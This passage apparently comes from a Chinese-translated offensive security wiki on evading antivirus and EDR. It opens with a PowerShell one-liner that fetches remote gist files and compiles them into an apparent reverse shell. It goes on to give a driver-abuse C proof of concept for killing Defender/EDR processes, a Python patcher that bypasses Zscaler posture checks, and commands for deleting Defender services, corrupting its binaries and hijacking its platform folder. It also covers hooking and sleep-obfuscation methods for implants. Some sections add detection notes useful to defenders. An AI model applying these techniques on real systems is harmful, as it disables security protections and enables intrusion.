powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/812060a13e57c815abe21ef04857b066/raw/81cd8d4b15925735ea32dff1ce5967ec42618edc/REV.txt', '.\REV.txt') }" && powershell -command "& { (New-Object Net.WebClient).DownloadFile('https://gist.githubusercontent.com/BankSecurity/f646cb07f2708b2b3eabea21e05a2639/raw/4137019e70ab93c1f993ce16ecc7d7d07aa2463f/Rev.Shell', '.\Rev.Shell') }" && C:\Windows\Microsoft.Net\Framework\v4.0.30319\Microsoft.Workflow.Compiler.exe REV.txt Rev.Shell
```


{{#ref}}
https://gist.github.com/BankSecurity/469ac5f9944ed1b8c39129dc0037bb8f
{{#endref}}

C# 混淆器列表：[https://github.com/NotPrab/.NET-Obfuscator](https://github.com/NotPrab/.NET-Obfuscator)

### C++

```
sudo apt-get install mingw-w64

i686-w64-mingw32-g++ prometheus.cpp -o prometheus.exe -lws2_32 -s -ffunction-sections -fdata-sections -Wno-write-strings -fno-exceptions -fmerge-all-constants -static-libstdc++ -static-libgcc
```

- [https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp](https://github.com/paranoidninja/ScriptDotSh-MalwareDevelopment/blob/master/prometheus.cpp)
- [https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/](https://astr0baby.wordpress.com/2013/10/17/customizing-custom-meterpreter-loader/)
- [https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf](https://www.blackhat.com/docs/us-16/materials/us-16-Mittal-AMSI-How-Windows-10-Plans-To-Stop-Script-Based-Attacks-And-How-Well-It-Does-It.pdf)
- [https://github.com/l0ss/Grouper2](https://github.com/l0ss/Grouper2)
- [http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html](http://www.labofapenetrationtester.com/2016/05/practical-use-of-javascript-and-com-for-pentesting.html)
- [http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/](http://niiconsulting.com/checkmate/2018/06/bypassing-detection-for-a-reverse-meterpreter-shell/)

### <span class="translation-source-anchor" id="using-python-for-build-injectors-example"></span>使用 Python 构建注入器示例：

- [https://github.com/cocomelonc/peekaboo](https://github.com/cocomelonc/peekaboo)

### <span class="translation-source-anchor" id="other-tools"></span>其他工具

```bash
# Veil Framework:
https://github.com/Veil-Framework/Veil

# Shellter
https://www.shellterproject.com/download/

# Sharpshooter
# https://github.com/mdsecactivebreach/SharpShooter
# Javascript Payload Stageless:
SharpShooter.py --stageless --dotnetver 4 --payload js --output foo --rawscfile ./raw.txt --sandbox 1=contoso,2,3

# Stageless HTA Payload:
SharpShooter.py --stageless --dotnetver 2 --payload hta --output foo --rawscfile ./raw.txt --sandbox 4 --smuggle --template mcafee

# Staged VBS:
SharpShooter.py --payload vbs --delivery both --output foo --web http://www.foo.bar/shellcode.payload --dns bar.foo --shellcode --scfile ./csharpsc.txt --sandbox 1=contoso --smuggle --template mcafee --dotnetver 4

# Donut:
https://github.com/TheWover/donut

# Vulcan
https://github.com/praetorian-code/vulcan
```

### <span class="translation-source-anchor" id="more"></span>更多

- [https://github.com/Seabreg/Xeexe-TopAntivirusEvasion](https://github.com/Seabreg/Xeexe-TopAntivirusEvasion)

## <span class="translation-source-anchor" id="bring-your-own-vulnerable-driver-byovd--killing-avedr-from-kernel-space"></span>自带易受攻击的驱动程序（BYOVD）——从内核空间终止 AV/EDR

Storm-2603 利用一个名为 **Antivirus Terminator** 的小型控制台实用程序，在投放勒索软件前禁用终端防护。该工具携带**自己易受攻击但经过签名的驱动程序**，并滥用它来执行特权内核操作，连受保护进程轻型（PPL）防病毒服务也无法阻止。<sup>[[12]](#references)</sup>

要点
1. **已签名的驱动程序**：写入磁盘的文件名为 `ServiceMouse.sys`，但其二进制文件实际上是 Antiy Labs“系统深度分析工具包”中的合法签名驱动程序 `AToolsKrnl64.sys`。由于该驱动程序带有有效的 Microsoft 签名，即使启用了驱动程序签名强制（DSE），它仍会加载。
2. **服务安装**：
   ```powershell
   sc create ServiceMouse type= kernel binPath= "C:\Windows\System32\drivers\ServiceMouse.sys"
   sc start  ServiceMouse
   ```
   第一行将该驱动程序注册为**内核服务**，第二行启动它，使 `\\.\ServiceMouse` 可从用户态访问。
3. 驱动程序公开的 **IOCTL**
   | IOCTL 代码 | 能力                              |
   |-----------:|-----------------------------------------|
   | `0x99000050` | 按 PID 终止任意进程（用于结束 Defender/EDR 服务） |
   | `0x990000D0` | 删除磁盘上的任意文件 |
   | `0x990001D0` | 卸载驱动程序并移除服务 |

   精简版 C 概念验证：
   ```c
   #include <windows.h>
   
   int main(int argc, char **argv){
       DWORD pid = strtoul(argv[1], NULL, 10);
       HANDLE hDrv = CreateFileA("\\\\.\\ServiceMouse", GENERIC_READ|GENERIC_WRITE, 0, NULL, OPEN_EXISTING, 0, NULL);
       DeviceIoControl(hDrv, 0x99000050, &pid, sizeof(pid), NULL, 0, NULL, NULL);
       CloseHandle(hDrv);
       return 0;
   }
   ```
4. **有效原因**：BYOVD 完全绕过用户态防护；在内核中执行的代码可以打开*受保护的*进程、终止它们，或篡改内核对象，而不受 PPL/PP、ELAM 或其他强化功能的限制。

检测/缓解
• 启用 Microsoft 的易受攻击驱动程序阻止列表（`HVCI`， `Smart App Control`），使 Windows 拒绝加载 `AToolsKrnl64.sys`。
• 监控新建的*内核*服务，并在驱动程序从所有用户均可写入的目录加载或不在允许列表中时发出警报。
•  留意用户态句柄访问自定义设备对象后，是否出现可疑的 `DeviceIoControl` 调用。

### <span class="translation-source-anchor" id="bypassing-zscaler-client-connector-posture-checks-via-on-disk-binary-patching"></span>通过修补磁盘上的二进制文件绕过 Zscaler Client Connector 的设备状态检查

Zscaler 的 **Client Connector** 在本地应用设备状态规则，并依赖 Windows RPC 将结果传达给其他组件。两项薄弱的设计选择使完全绕过成为可能：

1. 姿态评估完全在**客户端本地**进行（发送到服务器的只是一个布尔值）。
2. 内部 RPC 端点只会验证连接的可执行文件是否**由 Zscaler 签名**（通过 `WinVerifyTrust`）。<sup>[[11]](#references)</sup>

通过**修补磁盘上的四个已签名二进制文件**，可以使这两种机制失效：

| 二进制文件 | 已修补原始逻辑 | 结果 |
|--------|------------------------|---------|
| `ZSATrayManager.exe` | `devicePostureCheck() → return 0/1` | 始终返回 `1`，因此每项检查都会显示合规 |
| `ZSAService.exe` | 对 `WinVerifyTrust` 的间接调用 | 已替换为 NOP ⇒ 任何进程（即使未签名）都能连接到 RPC 管道 |
| `ZSATrayHelper.dll` | `verifyZSAServiceFileSignature()` | 替换为 `mov eax,1 ; ret` |
| `ZSATunnel.exe` | 隧道完整性检查 | 短路处理 |

最小化修补程序摘录：

```python
pattern = bytes.fromhex("44 89 AC 24 80 02 00 00")
replacement = bytes.fromhex("C6 84 24 80 02 00 00 01")  # force result = 1

with open("ZSATrayManager.exe", "r+b") as f:
    data = f.read()
    off = data.find(pattern)
    if off == -1:
        print("pattern not found")
    else:
        f.seek(off)
        f.write(replacement)
```

替换原始文件并重启服务堆栈后：

* **所有**姿态检查均显示为**绿色/合规**。
* 未签名或已修改的二进制文件可以打开命名管道 RPC 端点（例如 `\\RPC Control\\ZSATrayManager_talk_to_me`）。
* 受入侵的主机由此获得对 Zscaler 策略所定义内部网络的无限制访问权限。

此案例研究说明，只需修补几个字节，就能绕过纯客户端信任决策和简单的签名检查。

## <span class="translation-source-anchor" id="microsoft-defender-btrsys-trusted-functionality-abuse"></span>滥用 Microsoft Defender `BTR.sys` 的可信功能

Defender 的**启动时删除**驱动程序是经典 BYOVD 的一个有益反例。`BTR.sys` 是一个合法的 Microsoft 签名修复组件，不存在内存损坏漏洞，也不提供 IOCTL 接口；在获得管理员访问权限和 `SeLoadDriverPrivilege` 后，操作者可以伪造其私有修复事务，从而执行该驱动程序预期的 Ring-0 文件/注册表操作。这是一种**入侵后的 AV/EDR 中和手段，并非初始访问或权限提升**， 而且可以从目标自身的 `MpEngine.dll` `BOOTTIMETOOL` 资源中提取该驱动程序，无需导入引人注目的第三方驱动程序。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="staging-the-one-shot-driver"></span>暂存一次性驱动程序

Defender 通常会将资源释放为随机命名的 `[a-z]{8}.sys` 文件，并注册一个名称相似的内核服务。`DriverEntry` 会读取服务的 `Args` 值，打开所引用的 NTFS ADS，解密并验证操作列表， 写入反馈，并在成功执行后返回 `0xC0000056`（`STATUS_DELETE_PENDING`），使驱动程序卸载，而不是继续驻留。伪造服务具有以下特征值。<sup>[[36]](#references)[[37]](#references)</sup>

```text
Type         = 1
Start        = 1
ErrorControl = 0
ImagePath    = \??\C:\Windows\System32\drivers\<random>.sys
Group        = Boot Bus Extender
Args         = C:\Windows\System32\drivers\<random>.sys:changelist
```

`:changelist` 流中包含一个经过 RC4 加密的数据块。分析过的版本都复用一个固定的 256 字节密钥，因此加密并不构成授权边界。有效的明文包含一个 24 字节的全局标头（`Magic=0xFEE1DEAD`、`Version=2`、`PayloadOffset=0x10`、标头 CRC 和根据载荷生成的事务 ID），后接一个以空字符结尾的 UTF-16 反馈路径以及任意数量的项目。每个项目都包含一个 16 字节的标头（`DataSize`、`Action`、`HeaderCRC`、`DataCRC`），以及以**恰好四个 NUL 字节**结尾的特定操作数据。每个标头/数据区域都会单独使用 CRC-32 多项式 `0xEDB88320`、初始状态 `0xFFFFFFFF` 和**不做最终异或**（`~CRC32`）进行校验；每个区域都会重置 CRC 状态。<sup>[[36]](#references)[[37]](#references)</sup>

接受的操作 ID 可调用以下内核原语。<sup>[[36]](#references)[[37]](#references)</sup>

| ID | 项目数据 | 结果 |
| --- | --- | --- |
| 1 | `[UTF-16 path]` | 删除文件，包括已锁定的文件 |
| 2 | `[UTF-16 path]` | 删除空目录 |
| 3 | `[Flags][source][destination]` | 将文件移动到攻击者指定的受保护路径；目标路径为空时表示删除 |
| 4 | `[Flags][key path]` | 递归删除注册表项 |
| 5 | `[Flags][key path + "\\" + value]` | 删除注册表值 |
| 6 | `[Flags][type][size][key path + "\\" + value][data]` | 创建/更新注册表值，并创建缺失的项路径 |

对于操作 5 和 6，线上格式的键/值分隔符是**两个连续的反斜杠**；按常规格式编写的路径将无法正确拆分。反馈文件大体上会镜像请求，但每个项目的前四个数据字节会变成其执行结果的 `NTSTATUS`。对于没有前置标志字段的操作 1 和 2，BTR 会将路径移入末尾的四个保留字节，为该状态腾出空间。<sup>[[36]](#references)</sup>

### <span class="translation-source-anchor" id="btr_cli-workflow-and-early-boot-window"></span>`BTR_CLI` 工作流与早期启动窗口

[`BTR_CLI`](https://github.com/Dump-GUY/BTR_CLI) 实现了完整链路：从本机 Defender 中提取 `BTR.sys`，创建 `<random>.sys:changelist` 和反馈流，序列化/校验和计算/加密串联的操作， 直接创建服务注册表项，然后在 `-trigger now` 模式下调用 `NtLoadDriver`，或在 `-trigger boot` 模式下将其保留为系统启动驱动程序。直接暂存注册表可避开常规 SCM `CreateServiceW` 路径，因此**不会**产生服务安装事件 ID 7045。由启动触发的文件之后可以通过 `BTR_CLI.exe -cleanup <service_name>` 移除。<sup>[[36]](#references)[[37]](#references)</sup>

```powershell
# Runtime: remove protected security-service registrations from Ring 0
BTR_CLI.exe -chain -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WdFilter" -item "4|HKLM\SYSTEM\CurrentControlSet\Services\WinDefend" -trigger now

# Boot: delete a security driver before its user-mode protection stack starts
BTR_CLI.exe -a 1 -s "C:\Windows\System32\drivers\wd\WdFilter.sys" -trigger boot
```

`Start=0` 不可用，因为 BTR 会在存储堆栈和 `SystemRoot` 链接就绪之前，从 `DriverEntry` 执行文件 I/O。`Start=1` 搭配高优先级的 `Boot Bus Extender` 组，则会在阶段 1 执行：此时 NTFS 已可用，但许多系统启动安全驱动程序和用户模式 EDR 服务尚未初始化。诸如 `WdFilter` 之类的启动筛选驱动程序可能已经加载，但 BTR 可以在下次启动前移除其二进制文件或服务配置，也可以在 SCM 启动服务可执行文件之前将其删除。ELAM 无法弥补这一缺口，因为 BTR 在启动评估后运行，并且带有有效的 Microsoft 签名。<sup>[[36]](#references)</sup>

多个操作在一个事务中执行。PoC 会将操作 1 前置，用于处理硬编码路径 `\SystemRoot\Temp\BootClean.log`：BTR 创建此日志后，会处理自身的删除请求，并在卸载前将其移除。这会减少证据；而将反馈放在 `<random>.sys:<random>.dat` 中，则可连同驱动程序和两个数据流一起移除。<sup>[[36]](#references)[[37]](#references)</sup>

### <span class="translation-source-anchor" id="high-signal-detection-correlations"></span>高信号检测关联

仅基于签名的规则和 Microsoft 易受攻击驱动程序阻止列表，无法应对对 BTR 预期功能的滥用。建议优先采用以下行为关联，同时区分合法的 Defender 来源链与任意启动程序。<sup>[[36]](#references)</sup>

- **Sysmon 15：** `.sys:changelist` 的创建是 BTR 暂存过程中的普遍现象。同一个 `.sys` 文件上附加的 `.dat` ADS 尤其可疑，因为合法的 Defender 通常会将反馈放在 `C:\ProgramData\Microsoft\Windows Defender\Scans\RebootActions\` 之下。
- **没有 System 7045 的 Sysmon 12/13：** 关联直接创建 `HKLM\SYSTEM\CurrentControlSet\Services\<random>`（其中包含 `Args=...:changelist` 和 `Group=Boot Bus Extender`）的事件，且不存在匹配的 SCM 安装事件。
- **Sysmon 6 -> 23：** 关联已知 BTR 驱动程序从非 Defender 来源链加载，随后由 `System`/PID 4 执行文件删除的事件，尤其要关注安全软件二进制文件。
- **Sysmon 11 -> 23：** 对 `\SystemRoot\Temp\BootClean.log` 被 `System`/PID 4 快速创建并删除的情况发出警报。
- 限制并审计 `SeLoadDriverPrivilege` 的分配和启用；如果安全工具驱动程序是由 `cmd.exe`、PowerShell 或未知进程暂存的，仅有 Microsoft 签名并不足以证明其可信。

## <span class="translation-source-anchor" id="abusing-protected-process-light-ppl-to-tamper-avedr-with-lolbins"></span>滥用受保护进程轻型 (PPL) 通过 LOLBIN 篡改 AV/EDR

受保护进程轻型 (PPL) 通过签名者/级别层级实施保护，只有保护级别相同或更高的进程才能相互篡改。从攻击角度来说，如果你能够合法启动启用了 PPL 的二进制文件并控制其参数，就可以将良性功能（例如日志记录）转化为受限的、由 PPL 支持的写入原语，用于写入 AV/EDR 使用的受保护目录。<sup>[[16]](#references)[[17]](#references)[[18]](#references)[[19]](#references)[[20]](#references)</sup>

进程以 PPL 运行的条件
- 目标 EXE（以及任何已加载的 DLL）必须使用支持 PPL 的 EKU 签名。
- 必须使用以下标志，通过 CreateProcess 创建进程：`EXTENDED_STARTUPINFO_PRESENT | CREATE_PROTECTED_PROCESS`。
- 请求的保护级别必须与二进制文件的签名者匹配（例如，反恶意软件签名者使用 `PROTECTION_LEVEL_ANTIMALWARE_LIGHT`，Windows 签名者使用 `PROTECTION_LEVEL_WINDOWS`）。级别不匹配会导致创建失败。

另请参阅此处对 PP/PPL 和 LSASS 保护的更全面介绍：

{{#ref}}
stealing-credentials/credentials-protections.md
{{#endref}}

启动器工具
- 开源辅助工具：CreateProcessAsPPL（选择保护级别并将参数转发给目标 EXE）：
  - [https://github.com/2x7EQ13/CreateProcessAsPPL](https://github.com/2x7EQ13/CreateProcessAsPPL)<sup>[[19]](#references)</sup>
- 用法示例：

```text
CreateProcessAsPPL.exe <level 0..4> <path-to-ppl-capable-exe> [args...]
# example: spawn a Windows-signed component at PPL level 1 (Windows)
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe <args>
# example: spawn an anti-malware signed component at level 3
CreateProcessAsPPL.exe 3 <anti-malware-signed-exe> <args>
```

LOLBIN 原语：ClipUp.exe
- 已签名的系统二进制文件 `C:\Windows\System32\ClipUp.exe` 会自行启动，并接受一个参数，用于将日志文件写入调用方指定的路径。
- 以 PPL 进程启动时，文件写入操作会由 PPL 进程执行。
- ClipUp 无法解析包含空格的路径；要指向通常受保护的位置，请使用 8.3 短路径。

8.3 短路径辅助方法
- 列出短文件名：在每个父目录中运行 `dir /x`。
- 在 cmd 中推导短路径：`for %A in ("C:\ProgramData\Microsoft\Windows Defender\Platform") do @echo %~sA`

滥用链（抽象示意）
1) 使用启动器（例如 CreateProcessAsPPL），通过 `CREATE_PROTECTED_PROCESS` 启动支持 PPL 的 LOLBIN（ClipUp）。
2) 传入 ClipUp 的日志路径参数，以强制在受保护的 AV 目录中创建文件（例如 Defender Platform）。必要时使用 8.3 短文件名。
3) 如果目标二进制文件在运行时通常会被 AV 打开/锁定（例如 MsMpEng.exe），则通过安装一个可靠地更早运行的自动启动服务，将写入操作安排在启动时、AV 启动之前进行。使用 Process Monitor（启动日志记录）验证启动顺序。
4) 重新启动后，PPL 执行的写入会在 AV 锁定其二进制文件之前发生，从而破坏目标文件并阻止其启动。

调用示例（出于安全考虑，路径已删减/缩短）：

```text
# Run ClipUp as PPL at Windows signer level (1) and point its log to a protected folder using 8.3 names
CreateProcessAsPPL.exe 1 C:\Windows\System32\ClipUp.exe -ppl C:\PROGRA~3\MICROS~1\WINDOW~1\Platform\<ver>\samplew.dll
```

注意事项与限制
- 你无法控制 ClipUp 写入的内容，只能控制写入位置；因此，这种原语适用于破坏文件，而不适合精确注入内容。
- 需要本地管理员/SYSTEM 权限来安装/启动服务，并且需要安排重启时段。
- 时机至关重要：目标文件不能处于打开状态；在启动时执行可避免文件锁定。

检测
- 在启动前后创建带有异常参数的 `ClipUp.exe` 进程，尤其是其父进程为非标准启动器时。
- 新建服务被配置为自动启动可疑二进制文件，并且总是在 Defender/AV 之前启动。调查 Defender 启动失败前是否创建/修改了服务。
- 对 Defender 二进制文件/Platform 目录进行文件完整性监控；留意带有受保护进程标志的进程意外创建/修改文件。
- ETW/EDR 遥测：查找使用 `CREATE_PROTECTED_PROCESS` 创建的进程，以及非 AV 二进制文件异常使用 PPL 级别的情况。

缓解措施
- WDAC/代码完整性：限制哪些已签名二进制文件可作为 PPL 运行，以及允许它们由哪些父进程启动；阻止在非合法情境下调用 ClipUp。
- 服务管理：限制自动启动服务的创建/修改，并监控启动顺序是否遭到操纵。
- 确保已启用 Defender 防篡改和早期启动保护；调查表明二进制文件损坏的启动错误。
- 如果与你的环境兼容，可考虑在托管安全工具的卷上禁用 8.3 短文件名生成（务必充分测试）。

## <span class="translation-source-anchor" id="tampering-microsoft-defender-via-platform-version-folder-symlink-hijack"></span>通过平台版本文件夹符号链接劫持篡改 Microsoft Defender

Windows Defender 通过枚举以下路径下的子文件夹，选择其运行所用的平台：
- `C:\ProgramData\Microsoft\Windows Defender\Platform\`

它会选择字典序最高的版本字符串对应的子文件夹（例如 `4.18.25070.5-0`），然后从该位置启动 Defender 服务进程（并相应更新服务/注册表路径）。此选择过程会信任目录项，包括目录重解析点（符号链接）。管理员可利用这一点，将 Defender 重定向到攻击者可写入的路径，从而实现 DLL 侧加载或造成服务中断。<sup>[[21]](#references)[[22]](#references)</sup>

前提条件
- 本地管理员（需要此权限才能在 Platform 文件夹下创建目录/符号链接）
- 能够重启或触发 Defender 重新选择平台（开机时重启服务）
- 只需使用内置工具（mklink）

原理
- Defender 会阻止对自身文件夹的写入，但其平台选择过程会信任目录项，并选取字典序最高的版本，而不验证目标是否指向受保护/受信任的路径。

分步操作（示例）
1) 准备当前平台文件夹的可写副本，例如 `C:\TMP\AV`：
```cmd
set SRC="C:\ProgramData\Microsoft\Windows Defender\Platform\4.18.25070.5-0"
set DST="C:\TMP\AV"
robocopy %SRC% %DST% /MIR
```
2) 在 Platform 文件夹内创建一个指向你的文件夹、版本号更高的目录符号链接：
```cmd
mklink /D "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0" "C:\TMP\AV"
```
3) 触发平台选择（建议重启）：
```cmd
shutdown /r /t 0
```
4) 验证 MsMpEng.exe (WinDefend) 是否从重定向后的路径运行：
```powershell
Get-Process MsMpEng | Select-Object Id,Path
# or
wmic process where name='MsMpEng.exe' get ProcessId,ExecutablePath
```
你应该会看到新进程的路径位于 `C:\TMP\AV\` 下，并且服务配置/注册表也反映了该位置。

后渗透利用方式
- DLL 侧加载/代码执行：放置或替换 Defender 从其应用程序目录加载的 DLL，以便在 Defender 进程中执行代码。请参阅上文的 [DLL 侧加载与代理](#dll-sideloading--proxying)部分。
- 服务终止/拒绝：移除版本符号链接，这样下次启动时配置的路径就无法解析，导致 Defender 启动失败：
```cmd
rmdir "C:\ProgramData\Microsoft\Windows Defender\Platform\5.18.25070.5-0"
```

> [!TIP]
> 请注意，此技术本身无法提升权限；它需要管理员权限。

## <span class="translation-source-anchor" id="apiiat-hooking--call-stack-spoofing-with-pic-crystal-kit-style"></span>使用 PIC 进行 API/IAT 挂钩与调用栈伪造（Crystal Kit 风格）

红队可以将运行时规避从 C2 植入程序转移到目标模块本身：挂钩其导入地址表（IAT），并通过攻击者控制的位置无关代码（PIC）转发选定的 API。这使规避能力不再局限于许多工具包提供的少量 API（例如 CreateProcessA），并将相同的防护扩展到 BOF 和后渗透 DLL。<sup>[[3]](#references)[[4]](#references)[[5]](#references)</sup>

高级方法
- 使用反射式加载器（前置或伴随方式），将 PIC 代码块与目标模块一同暂存。PIC 必须独立自包含且与位置无关。
- 宿主 DLL 加载时，遍历其 IMAGE_IMPORT_DESCRIPTOR，并将目标导入项（例如 CreateProcessA/W、CreateThread、LoadLibraryA/W、VirtualAlloc）的 IAT 条目修补为指向精简的 PIC 包装函数。
- 每个 PIC 包装函数都会先执行规避操作，再通过尾调用转至真实 API 地址。常见的规避操作包括：
  - 在调用前后进行内存屏蔽/解除屏蔽（例如加密信标区域、将 RWX 改为 RX、更改页面名称/权限），然后在调用后恢复。
  - 调用栈伪造：构造一个看似无害的栈，并切换到目标 API，使调用栈分析解析出的栈帧符合预期。<sup>[[9]](#references)</sup>
- 为确保兼容性，导出一个接口，让 Aggressor 脚本（或同等工具）能够注册要为 Beacon、BOF 和后渗透 DLL 挂钩的 API。

为何在此处使用 IAT 挂钩
- 任何使用被挂钩导入项的代码都能生效，无需修改工具代码，也不依赖 Beacon 代理特定 API。
- 覆盖后渗透 DLL：挂钩 LoadLibrary* 可让你拦截模块加载（例如 System.Management.Automation.dll、clr.dll），并对这些模块的 API 调用应用相同的内存屏蔽/调用栈规避。
- 通过包装 CreateProcessA/W，可恢复可靠地使用创建进程的后渗透命令来对抗基于调用栈的检测。

最简 IAT 挂钩示意（x64 C/C++ 伪代码）
```c
// For each IMAGE_IMPORT_DESCRIPTOR
//  For each thunk in the IAT
//    if imported function == "CreateProcessA"
//       WriteProcessMemory(local): IAT[idx] = (ULONG_PTR)Pic_CreateProcessA_Wrapper;
// Wrapper performs: mask(); stack_spoof_call(real_CreateProcessA, args...); unmask();
```
备注
- 在重定位/ASLR 之后、首次使用导入项之前应用修补。TitanLdr/AceLdr 等反射式加载器展示了如何在已加载模块的 DllMain 中执行挂钩。
- 保持包装函数精简且兼容 PIC；通过修补前捕获的原始 IAT 值或 LdrGetProcedureAddress 来解析真实 API。
- 对 PIC 使用 RW → RX 转换，避免留下可写且可执行的页面。

调用栈伪造桩代码
- Draugr 风格的 PIC 桩代码会构建一条伪造的调用链（返回地址指向无害模块），然后转入真实 API。
- 这可以绕过那些要求从 Beacon/BOF 调用敏感 API 时必须具有标准调用栈的检测机制。
- 结合栈裁剪/栈拼接技术，在 API 序言执行前进入预期的栈帧。

运行集成
- 将反射式加载器前置到 post‑ex DLL 中，这样 DLL 加载时，PIC 和钩子就会自动初始化。
- 使用 Aggressor 脚本注册目标 API，使 Beacon 和 BOF 无需修改代码即可透明地采用相同的规避路径。

检测/数字取证与事件响应（DFIR）注意事项
- IAT 完整性：解析到非映像（堆/匿名）地址的条目；定期验证导入指针。
- 栈异常：返回地址不属于已加载映像；突然跳转到非映像 PIC；RtlUserThreadStart 的祖先关系不一致。
- 加载器遥测：进程内对 IAT 的写入、会修改导入跳板的早期 DllMain 活动、加载时意外创建的 RX 区域。
- 映像加载规避：如果钩取 LoadLibrary*，则监控可疑的自动化/CLR 程序集加载，并将其与内存伪装事件关联起来。

相关构建模块与示例
- 在加载期间执行 IAT 修补的反射式加载器（例如 TitanLdr、AceLdr）
- 内存伪装钩子（例如 simplehook）和栈裁剪 PIC（stackcutting）
- PIC 调用栈欺骗桩（例如 Draugr）


## <span class="translation-source-anchor" id="import-time-iat-hooking--sleep-obfuscation-crystal-palacepico"></span>导入时 IAT 钩取 + 睡眠混淆（Crystal Palace/PICO）

### <span class="translation-source-anchor" id="import-time-iat-hooks-via-a-resident-pico"></span>通过驻留 PICO 实现导入时 IAT 钩子

如果你控制反射式加载器，就可以在 `ProcessImports()` 执行**期间**，将加载器的 `GetProcAddress` 指针替换为自定义解析器；该解析器会优先检查钩子：<sup>[[6]](#references)[[7]](#references)[[8]](#references)</sup>

- 构建一个**驻留 PICO**（持久化 PIC 对象），使其在临时加载器 PIC 释放自身后仍能存续。
- 导出 `setup_hooks()` 函数，以覆盖加载器的导入解析器（例如 `funcs.GetProcAddress = _GetProcAddress`）。
- 在 `_GetProcAddress` 中，跳过序号导入，并使用基于哈希的钩子查找，例如 `__resolve_hook(ror13hash(name))`。如果存在钩子，就返回它；否则转交给真正的 `GetProcAddress`。
- 在链接时通过 Crystal Palace 的 `addhook "MODULE$Func" "hook"` 条目注册钩子目标。钩子之所以仍然有效，是因为它位于驻留 PICO 内部。

这样即可实现**导入时 IAT 重定向**，无需在加载后修补已加载 DLL 的代码段。

### <span class="translation-source-anchor" id="forcing-hookable-imports-when-the-target-uses-peb-walking"></span>当目标使用 PEB 遍历时强制引入可钩取的导入项

只有当函数实际存在于目标的 IAT 中时，导入时钩子才会触发。如果模块通过 PEB 遍历 + 哈希来解析 API（没有导入项），就强制添加一个真实导入项，以便加载器的 `ProcessImports()` 路径能够处理它：

- 将基于哈希的导出解析（例如 `GetSymbolAddress(..., HASH_FUNC_WAIT_FOR_SINGLE_OBJECT)`）替换为直接引用，例如 `&WaitForSingleObject`。
- 编译器会生成一个 IAT 条目，使反射式加载器解析导入项时能够进行拦截。

### <span class="translation-source-anchor" id="ekko-style-sleepidle-obfuscation-without-patching-sleep"></span>无需修补 `Sleep()` 的 Ekko 风格休眠/空闲混淆

不要修补 `Sleep`，而是挂钩植入程序实际使用的**等待/进程间通信原语**（`WaitForSingleObject(Ex)`、`WaitForMultipleObjects`、`ConnectNamedPipe`）。对于较长的等待，可将调用包装在 Ekko 风格的混淆链中，在空闲期间加密内存中的映像：<sup>[[31]](#references)[[27]](#references)</sup>

- 使用 `CreateTimerQueueTimer` 安排一系列回调，并通过构造好的 `CONTEXT` 帧调用 `NtContinue`。
- 典型链（x64）：将映像设为 `PAGE_READWRITE` → 使用 `advapi32!SystemFunction032` 对完整映射映像进行 RC4 加密 → 执行阻塞等待 → RC4 解密 → 遍历 PE 节，**恢复各节的权限** → 发出完成信号。
- `RtlCaptureContext` 提供一个 `CONTEXT` 模板；将其克隆到多个帧中，并设置寄存器（`Rip/Rcx/Rdx/R8/R9`）以执行每个步骤。

操作细节：对于较长的等待，返回“成功”（例如 `WAIT_OBJECT_0`），使调用方在映像被隐藏期间继续执行。这种模式可在空闲时段将模块从扫描器的视野中隐藏，并避免经典的“修补过的 `Sleep()`”特征。

检测思路（基于遥测）
- 大量 `CreateTimerQueueTimer` 回调指向 `NtContinue`。
- 在大型、连续且与映像大小相当的缓冲区上调用 `advapi32!SystemFunction032`。
- 对大范围内存调用 `VirtualProtect`，随后自定义恢复各节权限。

### <span class="translation-source-anchor" id="runtime-cfg-registration-for-sleep-obfuscation-gadgets"></span>为休眠混淆小工具进行运行时 CFG 注册

在启用了 CFG 的目标进程中，首次间接跳转到中间函数小工具（例如 `jmp [rbx]` 或 `jmp rdi`）通常会导致进程因 `STATUS_STACK_BUFFER_OVERRUN` 而崩溃，因为该小工具不存在于模块的 CFG 元数据中。要让 Ekko/Kraken 风格的链在经过强化的进程中持续运行：<sup>[[30]](#references)</sup>

- 将链中使用的每个间接跳转目标与 `NtSetInformationVirtualMemory(..., VmCfgCallTargetInformation, ...)` 以及 `CFG_CALL_TARGET_VALID` 条目一并注册。
- 对于已加载映像（`ntdll`、`kernel32`、`advapi32`）中的地址，`MEMORY_RANGE_ENTRY` 必须从**映像基址**开始，并覆盖**完整映像大小**。
- 对于手动映射/PIC/被覆盖的区域，则使用**分配基址**和分配大小。
- 不仅要标记分发小工具，还要标记通过间接方式到达的导出函数（`NtContinue`、`SystemFunction032`、`VirtualProtect`、`GetThreadContext`、`SetThreadContext`、等待/事件系统调用），以及任何将成为间接目标、由攻击者控制的可执行节。

这样一来，ROP/JOP 风格的休眠链就不再是“只在未启用 CFG 的进程中有效”，而成为可在 `explorer.exe`、浏览器、`svchost.exe` 及其他使用 `/guard:cf` 编译的终端进程中复用的原语。

### <span class="translation-source-anchor" id="cet-safe-stack-spoofing-for-sleeping-threads"></span>适用于 CET 的休眠线程栈伪造

完整替换 `CONTEXT` 容易引起注意，并且在 CET 影子栈系统上可能失效，因为伪造的 `Rip` 仍必须与硬件影子栈一致。更安全的休眠屏蔽模式如下：<sup>[[30]](#references)</sup>

- 选取同一进程中的另一个线程，通过 `NtQueryInformationThread` 读取其 `NT_TIB`/TEB 栈边界（`StackBase`、`StackLimit`）。
- 备份当前线程真实的 TEB/TIB。
- 使用 `GetThreadContext` 捕获真实的睡眠上下文。
- 将真实的 `Rip` **仅**复制到伪造上下文中，同时保持伪造的 `Rsp`/栈状态不变。
- 在睡眠期间，将伪造线程的 `NT_TIB` 复制到当前 TEB 中，使栈回溯器能够在合法的栈范围内展开调用栈。
- 等待结束后，恢复原始 TIB 和线程上下文。

这样既能保留与 CET 一致的指令指针，又能误导那些依赖 TEB 栈元数据验证栈展开的 EDR 栈回溯器。

